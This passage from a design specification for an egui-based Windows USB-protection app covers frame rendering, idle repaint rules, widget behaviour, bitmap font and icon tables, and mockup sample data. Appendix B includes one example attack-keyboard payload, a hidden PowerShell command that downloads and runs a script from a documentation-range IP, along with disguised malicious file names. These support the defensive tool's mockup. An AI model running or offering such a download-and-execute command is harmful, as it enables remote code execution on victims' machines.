let r = Rect::from_min_max(pos2(snap(r.min.x), snap(r.min.y)), pos2(snap(r.max.x), snap(r.max.y)));
let c = cell_px(cell_dip); let tile = n as f32 * c;            // physical px per texture repeat
let uv = Rect::from_min_max(pos2(r.min.x * ppp / tile + phase.x / n as f32, r.min.y * ppp / tile + phase.y / n as f32),
                            pos2(r.max.x * ppp / tile + phase.x / n as f32, r.max.y * ppp / tile + phase.y / n as f32));
painter.image(tex[n][k].id(), r, uv, ink_color);               // anchored to the window origin; phase = march/crawl offset in cells
```
- Pixel glyphs and icons: `u = (scale * ppp).round().max(1.0)` physical px per bitmap pixel; build quads at `origin_px + (gx*u, gy*u)` and divide by ppp. Reserve layout size `cols*u/ppp × rows*u/ppp`.
- Hairlines: draw 1 DIP lines as `rect_filled` of height `max(1, round(ppp)) / ppp` at snapped y; dotted lines are a B2 k2 strip 1 cell tall.
- Re-run layout on `ppp` change (egui does); cached glyph meshes are keyed by ppp.

### 14.5 What to draw each frame (immediate mode)
1. Fills: ground; rail `panel`; dock `panel`.
2. Title bar: wordmark mesh (cached), sub-text galley, buttons (hover fills from `Response`), state rule (one textured quad; march = phase offset).
3. Rail: status block field + D10 grain quad (+ sweep: the grain quad split into ~10 vertical strips with different `B4[k]`, only while the sweep runs) + word mesh (shadow mesh first) + switch; layers rows; device rows via `ScrollArea::show_rows` (only visible rows); footer.
4. Main: inspector header, optional banner, tabs, content in a `ScrollArea` (KV rows, tree, hex as galleys + rects), decide bar or file table (`show_rows`), dock.
5. Overlays: toast(s) with D9 shadow quads, popovers, tooltips.
Shape count is a few thousand at most; all dither costs one quad per region.

### 14.6 Keeping idle CPU at ~0 %
- eframe repaints only on input or `request_repaint*`. Never call `ctx.request_repaint()` unconditionally in `update`.
- At the end of `update`, compute the next deadline and call `ctx.request_repaint_after(d)` once:
  - ARMED idle: next whole minute (relative times); nothing if the window is hidden.
  - Any active animation: `1 / fps` of the fastest **visible** animation (M3 8 fps, M4 8 fps, M6 ~21 Hz, one-shots 30 fps until done).
  - Countdowns: next second boundary or next D4 level change, whichever is sooner.
- egui's `animate_value_with_time` requests its own repaints only while animating.
- Backend threads (low-level keyboard hook thread with its own message loop, device-notification window/thread, service pipe client, sandbox worker) never touch egui state directly: they push events into a channel and call `ctx.request_repaint()` (the `Context` is `Clone + Send`). Coalesce: key events during a hold trigger at most 30 repaints/s.
- The hook callback must return within microseconds: copy the KBDLLHOOKSTRUCT to a lock-free queue and decide block/pass from an atomic deadline. It must never wait on the UI.
- When the window is hidden: skip building the main UI except what is needed to show takeover/toast viewports.

### 14.7 Widgets
- Custom widgets use `ui.allocate_exact_size(size, Sense::click())` / `ui.interact(rect, id, Sense::click_and_drag())`, draw via `ui.painter()`, report `response.widget_info(...)` for AccessKit, and draw the 2 DIP focus ring when `response.has_focus()`.
- Hold-to-confirm: store `press_started_at` in `ctx.data_mut()`; progress = elapsed / 3 s while `response.is_pointer_button_down_on()` and the pointer is inside; ignore presses that began < 500 ms after the widget first appeared; keyboard path via `ui.input(|i| i.key_down(Key::Space))` while focused.
- Text inputs: egui `TextEdit` with a custom `frame(false)`, painting our own 32 DIP box; set `Visuals` selection colour to t1 bg / ground text, cursor t1, `extreme_bg_color` = raised.
- Scrollbars: thin 4 DIP square thumb `rule-strong` (hover t3), no track; set `Spacing::scroll` accordingly.

---

## Appendix A · Bitmaps (copy into code)

Source of truth: the `FONT` and `ICON` objects in `mockup.html` (the blocks below were generated from them).

### A.1 THRESHOLD 5×7 pixel face

Each glyph is 7 rows tall. Width is the row length (most glyphs 5, `:` `.` `!` `·` `'` are 1, `(` `)` and space are 3, `-` `<` `>` are 4). `#` = ink, `.` = empty. Advance = width + 1 (one empty column between glyphs). Line pitch = 10 rows (7 + 3).

```
0 (5)     1 (5)     2 (5)     3 (5)     4 (5)     5 (5)     
.###.     ..#..     .###.     #####     ...#.     #####     
#...#     .##..     #...#     ...#.     ..##.     #....     
#..##     ..#..     ....#     ..#..     .#.#.     ####.     
#.#.#     ..#..     ...#.     ...#.     #..#.     ....#     
##..#     ..#..     ..#..     ....#     #####     ....#     
#...#     ..#..     .#...     #...#     ...#.     #...#     
.###.     .###.     #####     .###.     ...#.     .###.     
```
```
6 (5)     7 (5)     8 (5)     9 (5)     A (5)     B (5)     
..##.     #####     .###.     .###.     .###.     ####.     
.#...     ....#     #...#     #...#     #...#     #...#     
#....     ...#.     #...#     #...#     #...#     #...#     
####.     ..#..     .###.     .####     #####     ####.     
#...#     .#...     #...#     ....#     #...#     #...#     
#...#     .#...     #...#     ...#.     #...#     #...#     
.###.     .#...     .###.     .##..     #...#     ####.     
```
```
C (5)     D (5)     E (5)     F (5)     G (5)     H (5)     
.###.     ####.     #####     #####     .###.     #...#     
#...#     #...#     #....     #....     #...#     #...#     
#....     #...#     #....     #....     #....     #...#     
#....     #...#     ####.     ####.     #.###     #####     
#....     #...#     #....     #....     #...#     #...#     
#...#     #...#     #....     #....     #...#     #...#     
.###.     ####.     #####     #....     .###.     #...#     
```
```
I (5)     J (5)     K (5)     L (5)     M (5)     N (5)     
.###.     ..###     #...#     #....     #...#     #...#     
..#..     ...#.     #..#.     #....     ##.##     #...#     
..#..     ...#.     #.#..     #....     #.#.#     ##..#     
..#..     ...#.     ##...     #....     #.#.#     #.#.#     
..#..     ...#.     #.#..     #....     #...#     #..##     
..#..     #..#.     #..#.     #....     #...#     #...#     
.###.     .##..     #...#     #####     #...#     #...#     
```
```
O (5)     P (5)     Q (5)     R (5)     S (5)     T (5)     
.###.     ####.     .###.     ####.     .####     #####     
#...#     #...#     #...#     #...#     #....     ..#..     
#...#     #...#     #...#     #...#     #....     ..#..     
#...#     ####.     #...#     ####.     .###.     ..#..     
#...#     #....     #.#.#     #.#..     ....#     ..#..     
#...#     #....     #..#.     #..#.     ....#     ..#..     
.###.     #....     .##.#     #...#     ####.     ..#..     
```
```
U (5)     V (5)     W (5)     X (5)     Y (5)     Z (5)     
#...#     #...#     #...#     #...#     #...#     #####     
#...#     #...#     #...#     #...#     #...#     ....#     
#...#     #...#     #...#     .#.#.     .#.#.     ...#.     
#...#     #...#     #.#.#     ..#..     ..#..     ..#..     
#...#     #...#     #.#.#     .#.#.     ..#..     .#...     
#...#     .#.#.     #.#.#     #...#     ..#..     #....     
.###.     ..#..     .#.#.     #...#     ..#..     #####     
```
```
: (1)     - (4)     . (1)     / (5)     % (5)     + (5)     
.         ....      .         ....#     ##..#     .....     
#         ....      .         ....#     ##..#     ..#..     
#         ....      .         ...#.     ...#.     ..#..     
.         ####      .         ..#..     ..#..     #####     
#         ....      .         .#...     .#...     ..#..     
#         ....      .         #....     #..##     ..#..     
.         ....      #         #....     #..##     .....     
```
```
! (1)     ? (5)     SPACE (3) · (1)     ' (1)     ( (3)     
#         .###.     ...       .         #         ..#       
#         #...#     ...       .         #         .#.       
#         ....#     ...       .         .         #..       
#         ...#.     ...       #         .         #..       
#         ..#..     ...       .         .         #..       
.         .....     ...       .         .         .#.       
#         ..#..     ...       .         .         ..#       
```
```
) (3)     < (4)     > (4)     = (5)     _ (5)     # (5)     
#..       ...#      #...      .....     .....     .#.#.     
.#.       ..#.      .#..      .....     .....     .#.#.     
..#       .#..      ..#.      #####     .....     #####     
..#       #...      ...#      .....     .....     .#.#.     
..#       .#..      ..#.      #####     .....     #####     
.#.       ..#.      .#..      .....     .....     .#.#.     
#..       ...#      #...      .....     #####     .#.#.     
```
```
× (5)     
.....     
#...#     
.#.#.     
..#..     
.#.#.     
#...#     
.....     
```

### A.2 12×12 glyphs

`#` = ink. `+` = fill pixel: drawn only where the B2 matrix in glyph coordinates is below the fill level `fk` (0..4); used for the shield fill (tray/state) and the pending box. `.` = empty.

```
shield         usb            keyboard       mouse          network        
.##########.   ....####....   ............   ....#####...   ....####....   
.#++++++++#.   ....#..#....   ............   ...#..#..#..   ....#..#....   
.#++++++++#.   ....#..#....   ############   ...#..#..#..   ....####....   
.#++++++++#.   ...######...   #..........#   ...#..#..#..   .....##.....   
.#++++++++#.   ...#....#...   #.##.##.##.#   ...#######..   .....##.....   
.#++++++++#.   ...#....#...   #..........#   ...#.....#..   .##########.   
.#++++++++#.   ...#....#...   #.##.##.##.#   ...#.....#..   .#........#.   
..#++++++#..   ...#.##.#...   #..........#   ...#.....#..   .#........#.   
..#++++++#..   ...#....#...   #..######..#   ...#.....#..   ###......###   
...#++++#...   ...#....#...   #..........#   ...#.....#..   #.#......#.#   
....#++#....   ...#....#...   ############   ....#...#...   ###......###   
.....##.....   ...######...   ............   .....###....   ............   
```
```
serial         disk           volume         cdrom          camera         
............   ............   ............   ....####....   ............   
............   ............   .##########.   ..##....##..   ...######...   
............   ############   #..........#   .#........#.   ..#......#..   
###########.   #..........#   #...####...#   .#........#.   .#...##...#.   
#.........#.   #..........#   #..#....#..#   #....##....#   .#..#..#..#.   
#.#.#.#.#.#.   ############   #..#.##.#..#   #...#..#...#   .#..#..#..#.   
.#.......#..   #..........#   #..#....#..#   #...#..#...#   .#...##...#.   
.#.#.#.#.#..   #.......##.#   #...####...#   #....##....#   ..#......#..   
..#######...   #..........#   #..........#   .#........#.   ...######...   
............   ############   .##########.   .#........#.   .....##.....   
............   ............   ............   ..##....##..   ...######...   
............   ............   ............   ....####....   ............   
```
```
chip           hub            check          info           warn           
............   .....##.....   ............   ............   .....##.....   
............   .....##.....   ............   ############   .....##.....   
...#.#.#.#..   .....##.....   ............   #..........#   ....#..#....   
..########..   .##########.   ..........##   #....##....#   ....#..#....   
..#......#..   .#...##...#.   .........##.   #..........#   ...#.##.#...   
###......###   .#...##...#.   .##.....##..   #....##....#   ...#.##.#...   
..#......#..   ###.####.###   ..##...##...   #....##....#   ..#..##..#..   
###......###   ###.####.###   ...##.##....   #....##....#   ..#......#..   
..#......#..   ............   ....###.....   #..........#   .#...##...#.   
..########..   ............   .....#......   ############   .#........#.   
...#.#.#.#..   ............   ............   ............   ############   
............   ............   ............   ............   ............   
```
```
danger         pending        copy           folder         sliders        
............   ............   ....########   ............   ............   
.##......##.   .##########.   ....#......#   .####.......   ..##........   
..##....##..   .#++++++++#.   ....#......#   #....######.   ############   
...##..##...   .#++++++++#.   ########...#   #..........#   ..##........   
....####....   .#++++++++#.   #......#...#   ############   ............   
.....##.....   .#++++++++#.   #......#...#   #..........#   .......##...   
....####....   .#++++++++#.   #......#...#   #..........#   ############   
...##..##...   .#++++++++#.   #......#####   #..........#   .......##...   
..##....##..   .#++++++++#.   #......#....   #..........#   ............   
.##......##.   .##########.   #......#....   #..........#   ....##......   
............   ............   ########....   ############   ############   
............   ............   ............   ............   ....##......   
```
```
lock           plug           arrowin        arrowout       keycap         
....####....   ...#....#...   .....##.....   ############   .##########.   
...#....#...   ...#....#...   .....##.....   ............   #..........#   
...#....#...   ...#....#...   .....##.....   ............   #....##....#   
...#....#...   .##########.   .....##.....   .....##.....   #...#..#...#   
.##########.   .#........#.   ..#..##..#..   ....####....   #...#..#...#   
.#........#.   .#........#.   ...#.##.#...   ...#.##.#...   #...####...#   
.#...##...#.   ..#......#..   ....####....   ..#..##..#..   #...#..#...#   
.#...##...#.   ...######...   .....##.....   .....##.....   #..........#   
.#........#.   .....##.....   ............   .....##.....   .##########.   
.#........#.   .....##.....   ............   .....##.....   ############   
.##########.   .....##.....   ############   .....##.....   ............   
............   .....##.....   ............   ............   ............   
```
```
speaker        clock          chevr          chevd          min            
............   ...######...   ............   ............   ............   
.....#......   ..#......#..   ............   ............   ............   
....##...#..   .#...##...#.   ....#.......   ............   ............   
###.#.#...#.   #....##....#   ....##......   ............   ............   
#..#..#.#..#   #....##....#   .....##.....   ..#......#..   ............   
#..#..#.#..#   #....####..#   ......##....   ..##....##..   ............   
#..#..#.#..#   #..........#   .....##.....   ...##..##...   ..########..   
###.#.#...#.   #..........#   ....##......   ....####....   ............   
....##...#..   .#........#.   ....#.......   .....##.....   ............   
.....#......   ..#......#..   ............   ............   ............   
............   ...######...   ............   ............   ............   
............   ............   ............   ............   ............   
```
```
max            chevu          close          
............   ............   ............   
............   ............   ............   
..########..   ............   ..#......#..   
..#......#..   .....##.....   ...#....#...   
..#......#..   ....####....   ....#..#....   
..#......#..   ...##..##...   .....##.....   
..#......#..   ..##....##..   .....##.....   
..#......#..   ..#......#..   ....#..#....   
..#......#..   ............   ...#....#...   
..########..   ............   ..#......#..   
............   ............   ............   
............   ............   ............   
```

Rendering notes for the glyphs: draw at ×1 (12 DIP) in rows, chips, reasons, buttons and the title bar; ×2 in device-row plates and banners; ×3 in the takeover device plate; ×4 in the inspector plate; ×8 for empty states. Colour by role (t1/t2/t3, state ink, `ground` on selected plates). The `shield` fill level `fk` (B2 in glyph space, 0..4) encodes state in the app mark and the tray icon: OFF 0, ARMED 1, HOLDING/HELD 2, LOCKED 4.

---

## Appendix B · Sample data used in the mockup

Flash drive (from `shield_log.jsonl`, 2026-12-12): `USB\VID_346D&PID_5678\FC134DFC01243` · SCSI `VendorC` / `ProductCode` / rev `3.20` · interface 08/06/50 (mass storage, SCSI, bulk-only) · disk `USBSTOR\DISK&VEN_VENDORC&PROD_PRODUCTCODE&REV_3.20\FC134DFC01243&0` · volume `E:` mounted 13:11:17.560 · WPD interfaces ×3 · 442 baseline devices · self-test OK. Values not in the log (bcdUSB 0x0200, bcdDevice 0x0100, 14.4 GiB, FAT32, 1C3A-55F0, port 3 / hub 1) are illustrative.
Keys held after its arrival (decoded from the log): `[CTRL+A] pl [ALT+TAB] [CAPS]×4 [CTRL+A] [BKSP]×10 plpp`. 26 key-downs, one auto-repeat run (9 backspaces at ~31 ms), human cadence.
Attack keyboard (frame C): 16D0:0753 composite, no strings, 47 keys at 4 ms (R1), payload `[WIN+R] powershell -w hidden -c "iwr http://192.0.2.44/p.ps1 -us…` (192.0.2.0/24 is a documentation range).
Held composite (frame D): 090C:1000 "Generic" / "Flash Disk", IF0 08/06/50 + IF1 03/01/01 boot keyboard (HID 1.11, report 63 B, EP 0x83 int 8 B 10 ms), 57-byte configuration descriptor shown in full.
Sandboxed drive (frame E): 13FE:4300 "USB DISK", 14 files: autorun.inf, Invoice_2026.pdf.lnk, photo[U+202E]gpj.exe, Setup.exe, song.mp3 (PE by magic), update.scr, run.vbs, Budget Q4.xlsm, desktop.ini, System Volume Information, scan_0412.pdf, IMG_0412.jpg, notes.txt, report.docx.
